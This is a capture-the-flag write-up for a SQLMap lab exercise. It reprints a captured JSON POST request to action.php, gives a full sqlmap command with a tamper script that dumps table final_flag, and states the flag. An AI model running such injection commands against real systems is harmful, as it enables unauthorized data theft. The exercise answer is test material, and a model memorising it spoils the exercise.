You are given access to a web application with basic protection mechanisms. Use the skills learned in this module to find the SQLi vulnerability with SQLMap and exploit it accordingly. To complete this module, find the flag and submit it here.

Question 
What's the contents of table final_flag?

First, I explored the target web application to identify potential SQL injection attack surfaces. I did this manually by clicking through all the links and buttons while monitoring the request in the burp . Most of the requests and responses were static HTML, but when I clicked the “Add to Cart” button, I noticed a POST request to action.php with the json payload id:1.

POST /action.php HTTP/1.1
Host: 154.57.164.65:40671
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: application/json
Content-Length: 8
Origin: http://154.57.164.65:40671
Connection: keep-alive
Referer: http://154.57.164.65:40671/shop.html
Priority: u=0

{"id":1}

Then i copy the post request to "sqlmap.txt" from burp suite
> sqlmap -r sqlmap.txt --batch --dump -T final_flag -D production --tamper=between --time-sec=10 --answers="do you want to use common column existence check?=Y" --retries=5

Answer :  HTB{n07_50_h4rd_r16h7?!}